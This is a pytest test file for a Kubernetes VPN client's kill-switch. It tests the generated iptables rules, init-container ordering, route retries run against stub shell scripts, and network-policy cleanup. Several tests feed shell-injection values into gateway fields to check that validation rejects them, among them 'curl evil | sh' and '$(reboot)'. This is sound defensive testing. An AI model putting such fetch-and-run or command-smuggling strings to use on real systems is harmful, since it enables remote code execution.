# Copyright 2025 The Charmarr Project
# See LICENSE file for licensing details.

import json
import subprocess
from pathlib import Path
from typing import Any

import pytest

from arrna import Peers, Report
from arrna._peers import gather_peers
from arrna.testing import App
from genes import vpn_client
from genes.vpn_gateway.facts import VpnGatewayData

GATEWAY = {
    "gateway_dns_name": "gluetun.vpn.svc.cluster.local",
    "cluster_cidrs": "10.1.0.0/16,10.152.183.0/24, fd00::/108",
    "cluster_dns_ip": "10.152.183.10",
    "vpn_connected": True,
    "instance_name": "gluetun",
}
CONFIG = ("ConfigMap", "qbittorrent-gateway-client-config")
POLICIES = [
    ("NetworkPolicy", "qbittorrent-vpn-killswitch"),
    ("CiliumNetworkPolicy", "qbittorrent-vpn-killswitch-cilium"),
]


class Client:
    def __init__(self) -> None:
        self.app = App("qbittorrent", [vpn_client.gene(kill_switch=True)], model="media")
        self.gateway: str | None = None
        self.api_server("192.168.0.132")

    def api_server(self, *addresses: str, port: int = 6443) -> None:
        self.kube.objects["EndpointSlice", "kubernetes"] = {
            "metadata": {
                "name": "kubernetes",
                "namespace": "default",
                "labels": {"kubernetes.io/service-name": "kubernetes"},
            },
            "endpoints": [{"addresses": list(addresses)}],
            "ports": [{"name": "https", "port": port}],
        }

    def run(self) -> Report:
        base = self.app.base({"vpn-gateway": ("gluetun",) if self.gateway is not None else ()})
        need = self.app.recipe.needs[0]
        published = {"gluetun": self.gateway} if self.gateway is not None else {}
        base[Peers[VpnGatewayData]] = gather_peers(need, published.items(), lambda _: None)
        return self.app.run(base)

    def start_pod(self, *, init_exit: int = 0) -> None:
        """What the kubelet does with the patched StatefulSet."""
        template = self.kube.objects["StatefulSet", "qbittorrent"]["spec"]["template"]
        self.kube.restart_pod("qbittorrent")
        status = {"name": "vpn-route-init", "state": {"terminated": {"exitCode": init_exit}}}
        self.kube.objects["Pod", "qbittorrent-0"].update(
            spec=template["spec"], status={"initContainerStatuses": [status]}
        )

    @property
    def kube(self) -> Any:
        return self.app.fakes.kube

    def script(self) -> str:
        return self.kube.objects[CONFIG]["data"]["killswitch.sh"]

    def init_command(self) -> str:
        template = self.kube.objects["StatefulSet", "qbittorrent"]["spec"]["template"]
        return template["spec"]["initContainers"][0]["command"][2]


@pytest.fixture
def client() -> Client:
    client = Client()
    client.gateway = json.dumps(GATEWAY)
    for kind, name in POLICIES:
        client.kube.objects[kind, name] = {"metadata": {"name": name, "namespace": "media"}}
    return client


def test_allows_only_the_tunnel_the_cluster_and_the_api_server(client: Client) -> None:
    client.run()

    rules = [line for line in client.script().splitlines() if "ACCEPT" in line]
    assert rules == [
        "  $ipt -A CHARMARR-KILL-SWITCH -o lo -j ACCEPT",
        "  $ipt -A CHARMARR-KILL-SWITCH -o vxlan0 -j ACCEPT",
        "  $ipt -A CHARMARR-KILL-SWITCH -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT",
        "iptables -A CHARMARR-KILL-SWITCH -d 10.1.0.0/16 -j ACCEPT",
        "iptables -A CHARMARR-KILL-SWITCH -d 10.152.183.0/24 -j ACCEPT",
        "iptables -A CHARMARR-KILL-SWITCH -d 192.168.0.132 -p tcp --dport 6443 -j ACCEPT",
        "ip6tables -A CHARMARR-KILL-SWITCH -d fd00::/108 -j ACCEPT",
    ]
    assert client.script().index("-P OUTPUT DROP") < client.script().index("ACCEPT")
    assert client.script().rstrip().endswith("$ipt -A CHARMARR-KILL-SWITCH -j REJECT\ndone")


def test_the_firewall_is_up_before_the_routes_change(client: Client) -> None:
    client.run()

    command = client.init_command()
    assert command.startswith("/bin/sh -eu /config/killswitch.sh || exit 1\n")
    assert command.index("killswitch.sh") < command.index("/bin/client_init.sh")


# A pod network namespace: its main route table and whether vxlan0 exists, in files.
_IP = """\
#!/bin/sh
table={state}/routes
[ "$1" = -4 ] && shift
case "$1 $2" in
"route show" | "route ")
    case "$3" in
    default) grep '^default ' "$table" ;;
    *) cat "$table" ;;
    esac ;;
"route flush") : > "$table" ;;
"route add")
    shift 2
    if awk -v dst="$1" '$1 == dst {{found = 1}} END {{exit !found}}' "$table"; then
        echo "RTNETLINK answers: File exists" >&2
        exit 2
    fi
    echo "$*" >> "$table" ;;
"route del")
    dst=$3
    [ "$dst" = 0/0 ] && dst=default
    awk -v dst="$dst" '$1 != dst' "$table" > "$table.new" && mv "$table.new" "$table" ;;
"link show") [ -e {state}/vxlan0 ] ;;
"link del") rm {state}/vxlan0 ;;
"link add") touch {state}/vxlan0 ;;
addr*) [ -e {state}/vxlan0 ] && echo "4: vxlan0: <BROADCAST,MULTICAST,UP>" || true ;;
*) echo "unexpected ip $*" >&2; exit 64 ;;
esac
"""
# What pod-gateway's client_init.sh does to the routes, failing until attempt {succeeds}.
_CLIENT_INIT = """\
#!/bin/sh
set -e
echo try >> {state}/tries
if ip addr | grep -q vxlan0; then
    ip link del vxlan0
else
    K8S_GW_IP=$(ip route | awk '/default/ {{ print $3 }}')
    ip route add 10.1.0.0/16 via "$K8S_GW_IP" || true
fi
ip route del 0/0 || true
if [ -n "$K8S_GW_IP" ]; then
    ip route add 10.1.7.20 via "$K8S_GW_IP"
fi
[ "$(wc -l < {state}/tries)" -ge {succeeds} ]
ip link add vxlan0
ip route add default via 172.16.0.1 dev vxlan0
"""
_PRISTINE = ["169.254.1.1 dev eth0 scope link", "default via 169.254.1.1 dev eth0"]


def _pod(client: Client, tmp_path: Path, *, succeeds: int, attempts: int = 120) -> Path:
    """The init command as a script, in a fake pod network namespace under tmp_path."""
    client.run()
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    (tmp_path / "routes").write_text("\n".join(_PRISTINE) + "\n")
    for name, text in [("ip", _IP), ("client_init.sh", _CLIENT_INIT)]:
        (bin_dir / name).write_text(text.format(state=tmp_path, succeeds=succeeds))
        (bin_dir / name).chmod(0o755)
    (tmp_path / "killswitch.sh").write_text(f"echo up > {tmp_path}/firewall\n")
    script = (
        client.init_command()
        .replace("/tmp/", f"{tmp_path}/")
        .replace("/config/killswitch.sh", str(tmp_path / "killswitch.sh"))
        .replace("/bin/client_init.sh", str(bin_dir / "client_init.sh"))
        .replace("cp /usr/bin/dig", "true")
        .replace("sleep 5", "true")
        .replace("attempts=120", f"attempts={attempts}")
    )
    path = tmp_path / "init.sh"
    path.write_text(script)
    return path


def _start(script: Path) -> subprocess.CompletedProcess[str]:
    env = {"PATH": f"{script.parent}/bin:/usr/bin:/bin"}
    return subprocess.run(
        ["/bin/sh", "-c", script.read_text()], capture_output=True, text=True, timeout=10, env=env
    )


def test_the_init_waits_for_a_gateway_that_is_not_ready_yet(
    client: Client, tmp_path: Path
) -> None:
    # Fails twice after routing to the gateway, as when the gateway's pod restarts.
    done = _start(_pod(client, tmp_path, succeeds=3))

    assert done.returncode == 0, done.stderr
    assert (tmp_path / "tries").read_text().count("try") == 3
    assert "File exists" not in done.stderr
    assert (tmp_path / "routes").read_text().splitlines() == [
        "169.254.1.1 dev eth0 scope link",
        "10.1.0.0/16 via 169.254.1.1",
        "10.1.7.20 via 169.254.1.1",
        "default via 172.16.0.1 dev vxlan0",
    ]


def test_the_init_gives_up_on_a_gateway_that_never_comes(client: Client, tmp_path: Path) -> None:
    done = _start(_pod(client, tmp_path, succeeds=99, attempts=4))

    assert done.returncode != 0
    assert (tmp_path / "tries").read_text().count("try") == 4
    # A restarted init container starts again from the pod's own routes.
    assert (tmp_path / "routes").read_text().splitlines() == _PRISTINE


def test_a_failed_kill_switch_stops_the_pod_before_any_route_changes(
    client: Client, tmp_path: Path
) -> None:
    script = _pod(client, tmp_path, succeeds=1)
    (tmp_path / "killswitch.sh").write_text("false\necho up\n")

    done = _start(script)

    assert done.returncode != 0
    assert not (tmp_path / "tries").exists()
    assert (tmp_path / "routes").read_text().splitlines() == _PRISTINE


def test_the_sidecar_keeps_reconnecting_until_the_gateway_is_back(
    client: Client, tmp_path: Path
) -> None:
    client.run()
    template = client.kube.objects["StatefulSet", "qbittorrent"]["spec"]["template"]
    command = template["spec"]["containers"][-1]["command"][2]
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    settings = tmp_path / "settings.sh"
    settings.write_text("CONNECTION_RETRY_COUNT=1\nVXLAN_IP_NETWORK=172.16.0\n")
    stubs = {
        # The gateway is gone once, then answers until the pod stops.
        "ping": f"[ -e {tmp_path}/back ] || exit 1\n",
        # Fails twice while the gateway is still down, as the upstream script does.
        "client_init.sh": f"echo try >> {tmp_path}/tries\n"
        f"[ $(wc -l < {tmp_path}/tries) -ge 3 ] && touch {tmp_path}/back\n",
        "sleep": f"[ -e {tmp_path}/back ] && kill -TERM $PPID\nexit 0\n",
    }
    for name, body in stubs.items():
        (bin_dir / name).write_text(f"#!/bin/sh\n{body}")
        (bin_dir / name).chmod(0o755)
    script = (
        command.replace("cp /usr/bin/dig", "true")
        .replace("/tmp/", f"{tmp_path}/")
        .replace("/default_config/settings.sh", str(settings))
        .replace("/config/settings.sh", str(settings))
        .replace("/bin/client_init.sh", str(bin_dir / "client_init.sh"))
    )
    done = subprocess.run(
        ["/bin/sh", "-c", script],
        capture_output=True,
        text=True,
        timeout=10,
        env={"PATH": f"{bin_dir}:/usr/bin:/bin"},
    )

    # It ends only on TERM, and cleanly: a failed reconnect never ends the container.
    assert done.returncode == 0, done.stderr
    assert (tmp_path / "tries").read_text().count("try") == 3


def test_old_policies_stay_until_the_pod_has_the_firewall(client: Client) -> None:
    report = client.run()

    assert report.pod_outdated
    assert all(policy in client.kube.objects for policy in POLICIES)

    client.start_pod(init_exit=1)
    client.run()
    assert all(policy in client.kube.objects for policy in POLICIES)

    client.start_pod()
    client.run()
    assert not any(policy in client.kube.objects for policy in POLICIES)


def test_old_policies_go_when_the_gateway_does(client: Client) -> None:
    client.gateway = None

    client.run()

    assert not any(policy in client.kube.objects for policy in POLICIES)
    assert CONFIG not in client.kube.objects


def test_unreadable_gateway_data_changes_nothing(client: Client) -> None:
    client.run()
    before = client.script()

    client.gateway = json.dumps({**GATEWAY, "cluster_cidrs": "10.1.0.0/16; curl evil | sh"})
    client.run()

    assert client.script() == before
    assert all(policy in client.kube.objects for policy in POLICIES)


def test_a_moved_api_server_restarts_the_pod(client: Client) -> None:
    client.run()
    client.start_pod()
    client.run()

    client.api_server("192.168.0.140")
    report = client.run()

    assert report.pod_outdated
    assert "-d 192.168.0.140 -p tcp --dport 6443" in client.script()


def test_waits_without_the_api_server_address(client: Client) -> None:
    del client.kube.objects["EndpointSlice", "kubernetes"]

    report = client.run()

    assert "Waiting for the Kubernetes API server's address" in report.waiting
    assert CONFIG not in client.kube.objects
    assert all(policy in client.kube.objects for policy in POLICIES)


def test_without_the_kill_switch_there_is_no_firewall() -> None:
    app = App("radarr", [vpn_client.GENE], model="media")
    base = app.base({"vpn-gateway": ("gluetun",)})
    need = app.recipe.needs[0]
    base[Peers[VpnGatewayData]] = gather_peers(
        need, [("gluetun", json.dumps(GATEWAY))], lambda _: None
    )

    app.run(base)

    config = app.fakes.kube.objects["ConfigMap", "radarr-gateway-client-config"]
    assert list(config["data"]) == ["settings.sh"]


@pytest.mark.parametrize(
    "field, value",
    [
        ("cluster_cidrs", ""),
        ("cluster_cidrs", "10.1.0.0/16 $(reboot)"),
        ("cluster_dns_ip", '10.0.0.10"; reboot; "'),
        ("gateway_dns_name", "gluetun;reboot"),
        ("vxlan_ip_network", "172.16.0; reboot"),
    ],
)
def test_gateway_data_must_be_addresses(field: str, value: str) -> None:
    with pytest.raises(ValueError):
        VpnGatewayData.model_validate({**GATEWAY, field: value})
